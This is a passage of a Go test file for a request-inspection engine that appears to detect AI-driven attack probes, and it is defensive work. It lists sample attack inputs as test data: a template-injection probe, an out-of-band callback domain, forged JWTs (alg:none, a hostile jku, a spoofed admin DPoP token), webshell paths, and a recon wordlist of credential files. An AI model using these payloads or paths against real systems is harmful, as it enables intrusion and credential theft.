			Method: http.MethodGet,
			Host:   "app.acme.example",
			URL:    &url.URL{Path: p},
		}
		res := InspectAgentic(rBait, p, "", AgenticOptions{})
		if !hasFinding(res, "mcp_probe") {
			t.Fatalf("expected mcp_probe on AI credential bait path %s, got %+v", p, res)
		}
	}

	// 7. Zero-alloc assertion on ClassifyRequestProbe.
	if allocs := testing.AllocsPerRun(500, func() {
		_ = ClassifyRequestProbe(http.MethodGet, shUsers.RouteHash, "/api/v1/users", "last_name=O%27Reilly&month=2026-12", "", 0, false)
		_ = ClassifyRequestProbe(http.MethodPost, shUsers.RouteHash, "/api/v1/users", "", `{"name":"{{48271*73919}}"}`, 0, false)
	}); allocs != 0 {
		t.Fatalf("ClassifyRequestProbe allocated %.2f allocs/op, want 0", allocs)
	}
}

func TestV170ZeroFPRFAPIJWTApolloRefererAndW9W10Signatures(t *testing.T) {
	// 1. FP-7.3 Referer Cloudflare Pages / Vercel 24-hex & 28-hex previews -> 0 findings!
	for _, ref := range []string{
		"https://0123456789abcdef01234567.pages.dev/app",
		"https://0123456789abcdef0123456789ab.pages.dev/app",
		"https://0123456789abcdef01234567.my-app.vercel.app/",
		"https://0123456789abcdef01234567.custom-partner.org/landing",
	} {
		rRef := &http.Request{
			Method: http.MethodGet,
			Host:   "api.bank.vn",
			URL:    &url.URL{Path: "/api/v1/orders"},
			Header: http.Header{"Referer": {ref}},
		}
		if res := InspectAgentic(rRef, "/api/v1/orders", "", AgenticOptions{}); res.Count != 0 {
			t.Fatalf("Referer %q triggered false positive: %+v", ref, res)
		}
	}
	// Explicit OAST in Referer MUST still fire!
	rOASTRef := &http.Request{
		Method: http.MethodGet,
		Host:   "api.bank.vn",
		URL:    &url.URL{Path: "/api/v1/orders"},
		Header: http.Header{"Referer": {"https://leak.oast.pro/cb"}},
	}
	if res := InspectAgentic(rOASTRef, "/api/v1/orders", "", AgenticOptions{}); !hasFinding(res, "oast_ssrf_probe") {
		t.Fatalf("explicit OAST domain in Referer missed: %+v", res)
	}

	// 2. FP-6.2 Apollo BatchHttpLink default batchMax=10 -> 0 findings!
	var apollo10 strings.Builder
	apollo10.WriteString("[")
	for i := 0; i < 10; i++ {
		if i > 0 {
			apollo10.WriteByte(',')
		}
		fmt.Fprintf(&apollo10, `{"operationName":"GetItem%d","query":"query GetItem%d { item(id: %d) { id name } }"}`, i, i, i)
	}
	apollo10.WriteString("]")
	rGQL := &http.Request{
		Method: http.MethodPost,
		Host:   "api.bank.vn",
		URL:    &url.URL{Path: "/graphql"},
		Header: http.Header{"Content-Type": {"application/json"}},
	}
	if res := InspectAgentic(rGQL, "/graphql", apollo10.String(), AgenticOptions{}); res.Count != 0 {
		t.Fatalf("Apollo BatchHttpLink batchMax=10 triggered false positive: %+v", res)
	}

	// 3. FP-6.4 FAPI/OIDC JWT:
	//    (a) Same registrable parent domain jku/x5u (sso.bank.vn <-> api.bank.vn, sso.bank.com.vn <-> api.bank.com.vn) -> 0 findings!
	//    (b) RFC 9449 DPoP ("typ":"dpop+jwt") & OpenID4VCI ("typ":"openid4vci-proof+jwt") with embedded "jwk":{...} (both before and after "typ") -> 0 findings!
	fapiSafe := []struct {
		host string
		hdr  string
		pay  string
	}{
		{"api.bank.vn", `{"alg":"RS256","jku":"https://sso.bank.vn/.well-known/jwks.json","kid":"k1"}`, `{"sub":"user-123"}`},
		{"api.bank.com.vn", `{"alg":"PS256","x5u":"https://sso.bank.com.vn/certs/fapi.pem","kid":"k2"}`, `{"sub":"user-123"}`},
		{"api.bank.vn", `{"typ":"dpop+jwt","alg":"ES256","jwk":{"kty":"EC","crv":"P-256","x":"f83OJ3D2xF1Bg8vub9tLe1gHMzV76e8Tus9uPHvRVEU","y":"x_FEzRu9m36HLN_tue659LNpXW6pCyStikYjKIWI5a0"}}`, `{"htm":"POST","htu":"https://api.bank.vn/token","jti":"abc"}`},
		{"api.bank.vn", `{"alg":"ES256","jwk":{"kty":"EC","crv":"P-256","x":"f83OJ3D2xF1Bg8vub9tLe1gHMzV76e8Tus9uPHvRVEU","y":"x_FEzRu9m36HLN_tue659LNpXW6pCyStikYjKIWI5a0"},"typ":"openid4vci-proof+jwt"}`, `{"iss":"wallet-client","aud":"https://issuer.bank.vn","nonce":"n1"}`},
	}
	for _, tc := range fapiSafe {
		tok := makeJWT(tc.hdr, tc.pay, "sigValid1234")
		if det, bad := InspectJWTString("Bearer "+tok, tc.host); bad {
			t.Fatalf("FAPI/DPoP safe JWT falsely flagged (%s): hdr=%s", det, tc.hdr)
		}
	}

	//    (c) Multi-tenant public suffix jku (evil.pages.dev vs app.pages.dev) AND DPoP typ spoofed with admin privilege claims -> caught!
	evilMultiTenant := makeJWT(`{"alg":"RS256","jku":"https://evil.pages.dev/jwks.json"}`, `{"sub":"u1"}`, "sigValid1234")
	if _, bad := InspectJWTString("Bearer "+evilMultiTenant, "app.pages.dev"); !bad {
		t.Fatal("missed multi-tenant public suffix jku injection on pages.dev")
	}
	spoofDPoPAdmin := makeJWT(`{"alg":"ES256","jwk":{"kty":"EC","crv":"P-256"},"typ":"dpop+jwt"}`, `{"sub":"admin","role":"admin"}`, "sigValid1234")
	if _, bad := InspectJWTString("Bearer "+spoofDPoPAdmin, "api.bank.vn"); !bad {
		t.Fatal("missed DPoP typ spoof paired with self-signed admin privilege claim")
	}

	//    (d) alg:none ("none", "None", "NONE", trailing whitespace "none ") across all 3 base64 alignments & expanded headers!
	expandedHeaders := []string{"X-Session-Token", "Token", "X-User-Token", "Apikey"}
	algNoneVariants := []string{
		`{"alg":"none "}`,
		`{"a":1,"alg":"none "}`,
		`{"ab":12,"alg":"NONE "}`,
		`{"abc":123,"alg":" None "}`,
	}
	for i, hj := range algNoneVariants {
		hdrName := expandedHeaders[i%len(expandedHeaders)]
		tok := makeJWT(hj, `{"sub":"user-1"}`, "")
		rTok := &http.Request{
			Method: http.MethodGet,
			Host:   "api.bank.vn",
			URL:    &url.URL{Path: "/api/v1/me"},
			Header: http.Header{hdrName: {tok}},
		}
		if res := InspectAgentic(rTok, "/api/v1/me", "", AgenticOptions{}); !hasFinding(res, "jwt_tamper") {
			t.Fatalf("missed alg:none variant %s in header %s: %+v", hj, hdrName, res)
		}
	}

	// 4. W10 AI Offensive Framework probes, headers, webshell URIs, /.config/claude/, and negative-alpha artex guards!
	for _, hdr := range []string{"X-Implant-Token", "X-ARTX-KEY", "X-Artex-Replay-Nonce"} {
		rH := &http.Request{
			Method: http.MethodGet,
			Host:   "api.bank.vn",
			URL:    &url.URL{Path: "/api/v1/users"},
			Header: http.Header{hdr: {"probe-1"}},
		}
		if res := InspectAgentic(rH, "/api/v1/users", "", AgenticOptions{}); !hasFinding(res, "agent_header") {
			t.Fatalf("missed W10 header %s: %+v", hdr, res)
		}
	}
	for _, wsPath := range []string{"/uploads/i1042.php", "/files/i99999.aspx", "/tmp/zz1234_cmd.jsp", "/zz98765.ashx"} {
		rWS := &http.Request{Method: http.MethodGet, Host: "api.bank.vn", URL: &url.URL{Path: wsPath}}
		if res := InspectAgentic(rWS, wsPath, "", AgenticOptions{}); !hasFinding(res, "agent_header") {
			t.Fatalf("missed intent-counter webshell URI %s: %+v", wsPath, res)
		}
	}
	rClaudeCfg := &http.Request{Method: http.MethodGet, Host: "api.bank.vn", URL: &url.URL{Path: "/.config/claude/credentials.json"}}
	if res := InspectAgentic(rClaudeCfg, "/.config/claude/credentials.json", "", AgenticOptions{}); !hasFinding(res, "mcp_probe") {
		t.Fatalf("missed /.config/claude/ credential probe: %+v", res)
	}
	for _, markerBody := range []string{
		"cmd=OSPROBE_9912",
		"q=hexstrikexsstest123",
		"cb=/hermes-results/job-12",
		"data=ARTEX_WRITE_PROBE",
		"status=ARTX_PERSIST_OK",
	} {
		rM := &http.Request{Method: http.MethodPost, Host: "api.bank.vn", URL: &url.URL{Path: "/api/v1/notes"}}
		if res := InspectAgentic(rM, "/api/v1/notes", markerBody, AgenticOptions{}); !hasFinding(res, "agent_header") {
			t.Fatalf("missed W10 marker %q: %+v", markerBody, res)
		}
	}
	for _, calibQ := range []string{
		"user=zz_no_such_user",
		"host=zzq.nonexistent",
		"slug=zzz-nonexistent",
		"slug=zzz_nonexistent",
		"id=nonexistent-i001",
	} {
		rC := &http.Request{Method: http.MethodGet, Host: "api.bank.vn", URL: &url.URL{Path: "/api/v1/check", RawQuery: calibQ}}
		if res := InspectAgentic(rC, "/api/v1/check", "", AgenticOptions{}); !hasFinding(res, "honeypot_awareness_probe") {
			t.Fatalf("missed ARTEX calibration marker %q: %+v", calibQ, res)
		}
	}
	// Negative-alpha guard Zero-FPR: Cartex, Smartextractor, nonexistent-item, /i18n.php -> 0 findings!
	for _, benignPath := range []string{"/products/Cartex_write_probe_tool", "/docs/Smartextractor", "/blog/nonexistent-item", "/i18n.php"} {
		rB := &http.Request{Method: http.MethodGet, Host: "api.bank.vn", URL: &url.URL{Path: benignPath}}
		if res := InspectAgentic(rB, benignPath, "", AgenticOptions{}); res.Count != 0 {
			t.Fatalf("W10 false positive on %s: %+v", benignPath, res)
		}
	}

	// 5. W9 LookupThemeWordlistIndex: 256 unique non-alphabetical entries, 0 collisions, 0 allocs/op!
	seenIdx := make(map[uint16]string, ThemeWordlistCount())
	for wantIdx, p := range themeWordlistV17 {
		gotIdx, ok := LookupThemeWordlistIndex("/" + p)
		if !ok || int(gotIdx) != wantIdx {
			t.Fatalf("LookupThemeWordlistIndex(%q) = (%d, %v), want (%d, true)", "/"+p, gotIdx, ok, wantIdx)
		}
		if prev, dup := seenIdx[gotIdx]; dup {
			t.Fatalf("duplicate wordlist index %d for %q and %q", gotIdx, prev, p)
		}
		seenIdx[gotIdx] = p
	}
	for _, reqPath := range []string{
		".env", "/.git/config", "/robots.txt", "/sitemap.xml", "/swagger.json", "/openapi.json",
		"/v2/api-docs", "/graphql", "/actuator/env", "/actuator/health", "/backup/", "/backups",
		"/config.json", "/wp-config.php.bak", "/admin", "/login", "/api/v1/users", "/api/v1/auth",
		"/api/v1/config", "/api/v1/admin", "/debug/pprof", "/server-status", "/.aws/credentials",
		"/.claude/.credentials.json", "/.mcp.json",
	} {
		if _, ok := LookupThemeWordlistIndex(reqPath); !ok {
			t.Fatalf("LookupThemeWordlistIndex(%q) missing required recon path", reqPath)
		}
	}
	if _, ok := LookupThemeWordlistIndex("/completely-random-unmapped-slug-99182"); ok {
		t.Fatal("unexpected hit on unmapped random slug in LookupThemeWordlistIndex")
	}
	if allocs := testing.AllocsPerRun(500, func() {
		_, _ = LookupThemeWordlistIndex("/api/v1/users?limit=10")
		_, _ = LookupThemeWordlistIndex("/unmapped-slug")
	}); allocs != 0 {
		t.Fatalf("LookupThemeWordlistIndex allocated %.2f allocs/op, want 0", allocs)
	}
}
